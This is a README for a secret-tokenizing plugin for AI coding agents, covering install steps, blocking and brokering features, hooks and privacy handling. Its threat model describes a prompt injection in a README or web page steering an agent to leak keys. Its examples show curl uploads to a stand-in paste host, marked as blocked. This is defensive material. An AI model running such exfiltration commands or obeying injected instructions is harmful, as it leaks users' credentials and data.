<p align="center">
  <img src="assets/banner.svg" alt="ShieldVault: your secrets never reach the model" width="900">
</p>

<h3 align="center">The confidentiality layer for AI coding agents.</h3>

<p align="center">
  Your agent builds, runs and ships your production app with your real Stripe keys, database passwords and customer data,<br>
  <b>and never once holds them.</b><br><br>
  Local · deterministic · fails closed · zero extra tokens · MIT
</p>

---

## The problem

An AI coding agent is the most privileged process on your machine. It reads `.env`, runs your server, tails your logs and calls APIs, and everything it reads goes into a model's context. One prompt injection hidden in a README, an issue or a web page, and your live keys can be sent anywhere. Telling the agent "don't read .env" doesn't work: it needs those values to do its job.

## The layer

ShieldVault puts a vault between your secrets and the agent. The agent works exactly as before, but every secret it touches is a stand-in token. The real values live in an encrypted vault on your machine and come out in only three places, all controlled by ShieldVault.

<p align="center"><img src="assets/architecture.svg" alt="ShieldVault architecture: your secrets on one side, the AI agent on the other, the ShieldVault layer in between" width="900"></p>

| | What ShieldVault does | The agent experiences |
|---|---|---|
| 🔐 **Capture** | At session start, every `.env` file and secret environment variable is loaded into the vault. | It knows `STRIPE_SECRET_KEY` exists; it only ever sees `[API_KEY_7f3a]`. |
| 🔒 **Tokenize** | Any secret in a file, command output, error or your own chat message becomes a token before the model sees it. | Normal output, with tokens where secrets were. |
| ↩ **Restore** | A token written into an approved project file becomes the real value on disk. | "I wrote the key to `.env`." It did, and the right key is there. |
| 🔑 **Broker** | A token sent to its own provider (a Stripe key to `api.stripe.com`) is swapped for the real key at the moment of the call. | `curl` to Stripe just works. |
| ⛔ **Block** | A protected value headed anywhere else (a paste site, a webhook, an MCP server, a new git remote) is denied. | The call is refused with a reason. |

The agent doesn't get worse at its job. It just can't leak what it never had.

<p align="center"><img src="assets/band-demo.svg" alt="ShieldVault in Claude Code: tokens in tool output, a blocked upload, a restore into a file" width="860"></p>

## Install in 30 seconds

You need **Node.js 20+** (`node -v`). Pick one way:

**1. In Claude Code in the terminal**, type:

```
/plugin install shieldvault --marketplace wakeawakee/ShieldVault
```

**2. From any terminal** (works for the Desktop app and VS Code too):

```bash
claude plugin marketplace add wakeawakee/ShieldVault && claude plugin install shieldvault@shieldvault
```

**3. Ask Claude** (best in the Desktop app and VS Code, where `/plugin install` doesn't take arguments): *"Install the ShieldVault plugin from wakeawakee/ShieldVault."* Claude runs the command above and asks you to approve it.

Then **start a new session**. The ShieldVault band appears above the chat box. That's it: protection is on in every project.

<details><summary>Other options</summary>

- Older Claude Code (before 2.1.275): `/plugin marketplace add wakeawakee/ShieldVault`, then `/plugin install shieldvault@shieldvault`.
- Share with your team through the repo: add `-s project` to the terminal command. It goes into `.claude/settings.json`.
- Update: `claude plugin marketplace update shieldvault`. Remove: `claude plugin uninstall shieldvault@shieldvault`.
- Needs Node.js 20+. Without it the hooks cannot start, and the band says in red that protection is off.
</details>

## What you see

**Above the chat box**, a live band. In the terminal it is one animated line; in the Desktop app, VS Code and mobile it is a coral-outlined card with an animated shield, large native text and clear counters:

```
🛡 ShieldVault ON ··░▒▓█··  │ 🔒 21 shielded · ↩ 3 restored · ⛔ 1 blocked · ⚠ 1 secret committed to git   Audit  Stats  Report  Details
```

It scans while Claude works, counts up when values are shielded, flashes red on a block and sweeps green on a restore. **Details** opens one-click security skills and the full numbers. It turns red if protection is paused or not running, and leaves other plugins' bands (ponytail, for example) in place.

**In the chat**, a badge under every tool call ShieldVault acted on, so you can see exactly where it stepped in:

```
● Read(.env)
  ⎿ 🛡 2 sensitive values tokenized · API_KEY · EMAIL
● Write(.env)
  ⎿ ↩ 1 real value restored into .env · Claude saw only tokens
● Bash(curl -d @data.csv https://paste.example)
  ⎿ ⛔ ShieldVault blocked Bash → paste.example · your protected value stayed on this machine
```

On Desktop and VS Code the badge animates in (the shield pops, a light sweep crosses once). All animation follows your reduced-motion setting.

## Typed in chat

```
you      my OTP is 482913 and STRIPE_SECRET_KEY=YOUR_STRIPE_KEY  put it in .env
Claude   sees: my OTP is [OTP_3k9a] and STRIPE_SECRET_KEY=[API_KEY_7f3a]  put it in .env
.env     STRIPE_SECRET_KEY=YOUR_STRIPE_KEY        ← real value, written by ShieldVault
```

Claude can store the key, reference it and reason about it, without ever seeing it. If the interface module is off, a prompt that still holds a secret is blocked instead of sent.

## 12 security skills

Type `/security <name>`, or `/shieldvault:<name>`, or just ask ("what can the agent see in this repo?"). No skill ever prints a real value: findings show `file:line`, type and a `#fingerprint`.

| Command | Answers |
|---|---|
| `/security audit` | **What can the agent read and do here, and what should I fix first?** Secrets, credential files, personal data, git leaks, risky permissions, in one ranked report. |
| `/security exposure` | Does Claude know my keys? What reached the model this session, by type. |
| `/security env-check` | Every `.env`: key names, live-looking secrets, gitignored or committed, missing from `.env.example`. |
| `/security git-leaks` | Every secret ever committed on any branch, even deleted ones, and which to rotate. |
| `/security permissions` | What Claude may do without asking: allow rules, bypass mode, MCP servers, inline credentials in settings. |
| `/security guardrails` | Set up or review rules: never-restore paths, custom detectors (employee IDs…), deny rules for credential files. |
| `/security precommit` | Install a git hook that blocks any commit (yours or the agent's) that adds a secret. |
| `/security rotate` | Step-by-step rotation for a leaked key (Stripe, GitHub, AWS, OpenAI…), without the new key entering the chat. |
| `/security redact <file>` | A redacted copy of a log or dataset, safe to paste into an issue, Slack or another AI. |
| `/security add-secret <NAME>` | Give Claude a new API key without typing it in the chat. |
| `/security launch-check` | Is my web app safe to put online? Access rules, sign-in, input, payments, AI features. |
| `/security shieldnet` | Add ShieldNet, a safety net with a private traffic panel, to your app. |

Plus `/shieldvault status | stats | report | pause | resume | policy [trust] | allow <word> | paste <file>`. `/shieldvault stats` shows lifetime totals with a line you can share.

## ShieldNet: a safety net for the app you ship

ShieldVault protects you while you build. **ShieldNet** watches the app once it is live: one file, no dependencies, added only when you ask. Open `/shieldnet` on your own site, enter your password, and see live traffic, errors, attack attempts and missing security headers.

It only watches by default, so your app behaves as before, and it steps aside if it ever fails. Works with Express, plain Node, Hono, Bun and Deno. [Guide and limits](docs/shieldnet.md)

## Using keys without seeing them

The agent can call a key's own API with the token, and ShieldVault inserts the real key at that moment:

```bash
curl https://api.stripe.com/v1/balance -u [API_KEY_7f3a]:      # works: the Stripe key goes only to Stripe
curl https://paste.example -d [API_KEY_7f3a]                    # blocked: anywhere else is denied
```

Built in for Stripe, Anthropic, OpenAI, GitHub, Slack and SendGrid. Only a single plain `curl` over https to the provider's exact host qualifies: no pipes, redirects, proxies or file uploads. Add your own provider in your policy (`broker_bindings`), or turn this off with `broker: false`. The real key is still visible to you in your own permission prompt, but never to the model.

## What it protects

API keys and tokens (Anthropic, OpenAI, Stripe, GitHub, AWS and more), passwords, `KEY=value` secrets, private keys, JWTs, one-time codes, emails, phone numbers, payment cards, IBANs, person names and national ID numbers. Add your own (employee IDs, customer numbers, codenames) in a policy:

```yaml
# ~/.claude/plugins/data/shieldvault-shieldvault/policy.yaml   (/shieldvault policy shows the path)
custom_detectors:
  - type: EMPLOYEE_ID          # becomes [EMPLOYEE_ID_k3f9]
    pattern: "EMP-\\d{6}"
```

A project's `.shieldvault/policy.yaml` can always make protection stricter. It can loosen it only after you run `/shieldvault policy trust`, because whoever controls the repo controls that file.

## Guarantee

A sensitive value ShieldVault detects does not enter Claude's context and is not sent to a network destination, whether it came from a file, a command, an error or your own message. Every check fails closed: if ShieldVault cannot check something, it withholds or blocks it, never passes it through. Values it does not detect, and what Claude might infer from context, are outside this guarantee.

**Measured:** precision 1.000 and recall 0.984 on 2,000 labelled samples with 400 hard negatives (0 false positives); under 0.1 s added per tool call; in an end-to-end prompt-injection run with real `claude -p`, the exfiltration call was denied and the attacker's server received 0 bytes.

## Privacy and data handling

- **Runs locally.** Everything happens on your machine. ShieldVault makes no network requests of its own, has no telemetry, needs no account or API key, and calls no model, so it adds no token cost.
- **Reads, to protect them:** your project's `.env` and `.env.*` files (two folders deep) and the values of secret-named environment variables (names containing KEY, SECRET, TOKEN, PASSWORD, DATABASE_URL and similar). The values go only into the encrypted vault, never to the model, a log or the network.
- **Stores**, in the plugin data folder (`~/.claude/plugins/data/…`): an AES-256-GCM encrypted vault per session (wiped at session end, swept after 24 h), a 0600 key file, a state file and `audit.jsonl` with counts, type names, token ids and destinations only. Never a real value.
- **Changes:** tool output Claude reads (values become tokens), Write/Edit input inside your project (tokens become values), prompts you type (secrets become tokens), and a `curl` to a key's own provider (the token becomes the key for that one call). `/security precommit` installs a git pre-commit hook only when you run it.
- **Pause:** `/shieldvault pause` lasts for the current session only and the band stays red. To turn it off for good, disable the plugin with `/plugin`.

## What runs on your machine

Every program ShieldVault starts, and why. All are files in this plugin; nothing is downloaded.

**Hooks** (`hooks/hooks.json`, each started as `node <plugin>/hooks/bin/<name>.js`):

| Hook | File | What it does |
|---|---|---|
| SessionStart | `session-start.js` | Checks Node, opens the vault, captures `.env` values and secret environment variables into it, writes the session state file. |
| UserPromptSubmit | `prompt-submit.js` | Blocks a prompt that still holds a secret (safety net when the interface module is off). |
| PreToolUse | `pre-tool.js` | Restores tokens in Write/Edit inside the project; rewrites a qualifying `curl` to its provider with the real key; denies calls that would send a protected value anywhere else; denies a `git commit` that adds a credential. It runs `git` read-only (`git show`, `git remote`, `git diff`, `git ls-files`) to check commits and pushes. |
| PostToolUse | `post-tool.js` | Replaces sensitive values in tool output with tokens before Claude reads it. |
| SessionEnd | `session-end.js` | Wipes the session's vault. |

The hooks answer with Claude Code's documented JSON. They never approve a tool call: they either leave it to your normal permission flow, change its input (restore or broker), or deny it.

**Interface module** (`hooks/register.tsx`), which draws the band, badges, toasts and the report pane. It makes no network calls. It runs exactly these programs, from the plugin folder, with fixed arguments:

| Command | When | Why |
|---|---|---|
| `node hooks/bin/prompt-shield.js` | Each prompt you send | Swaps secrets you typed for tokens (the prompt text goes in on standard input, the tokenized text comes back). |
| `node hooks/bin/sanitize.js` | A tool call that failed | Tokenizes its error text, which the PostToolUse hook does not see. |
| `node hooks/bin/scan.js summary` | Session start and Rescan | Counts secrets and credential files in the project for the band. Prints counts only. |

It writes only these files: the session's pause file (`/shieldvault pause` and `resume`), the list of words you said are not secret (`/shieldvault allow`) and `trusted-policies.json` (`/shieldvault policy trust`, a sha256 of the policy you trusted), all in the plugin data folder. It keeps one setting in Claude Code's plugin store: whether the band's Details view is open. It edits no build, start-up, settings or instructions file. It hashes the policy with the runtime's built-in `crypto.subtle`; there is no other reflective or dynamic code in it.

**MCP server** `vault` (`.mcp.json`, started as `node <plugin>/dist/mcp.js`, local stdio only): the tools `shield_status`, `shield_explain`, `shield_paste`, `shield_scan`, `shield_redact` and `shield_guard`, used by the skills. It reads project files you name, writes a redacted copy or a pre-commit hook only when a skill asks, and makes no network calls.

**Skills** (`skills/*/SKILL.md`) are instructions for Claude. When the MCP server is unavailable they fall back to `node <plugin>/hooks/bin/scan.js <check>`.

Requires Node.js 20 or newer. If Node is missing the hooks cannot start, and the band says in red that protection is off.

## FAQ

**Does Claude get worse at my task?** No. It works with tokens the way it works with any value: it can write them into config, compare them and pass them between files. Only sending them off your machine is blocked.

**What if a hook crashes?** It fails closed: output is withheld and risky calls are denied, never passed through unchecked. If Node itself is missing the hooks cannot start, and the band turns red to tell you protection is off.

**What does it capture at start?** Values from `.env` and `.env.*` files in the project (two folders deep; `.env.example` and friends are skipped) and secret-named environment variables such as `STRIPE_SECRET_KEY` or `DATABASE_URL`. Claude is told the variable names, never the values. Programs you run still read the real values from the files.

**Does it slow things down?** Each tool call takes under 0.1 s longer, most of it Node start-up. There is no extra model usage.

## More

[Website](https://wakeawakee.github.io/ShieldVault/) · [ShieldNet guide](docs/shieldnet.md) · [Troubleshooting](docs/troubleshooting.md) · [Security policy](SECURITY.md) · [Changelog](CHANGELOG.md)

No tool can make software unhackable. ShieldVault and ShieldNet lower the risk; they don't replace updates, reviews and good passwords.

## Support

Issues and requests: https://github.com/wakeawakee/ShieldVault/issues

MIT licensed.
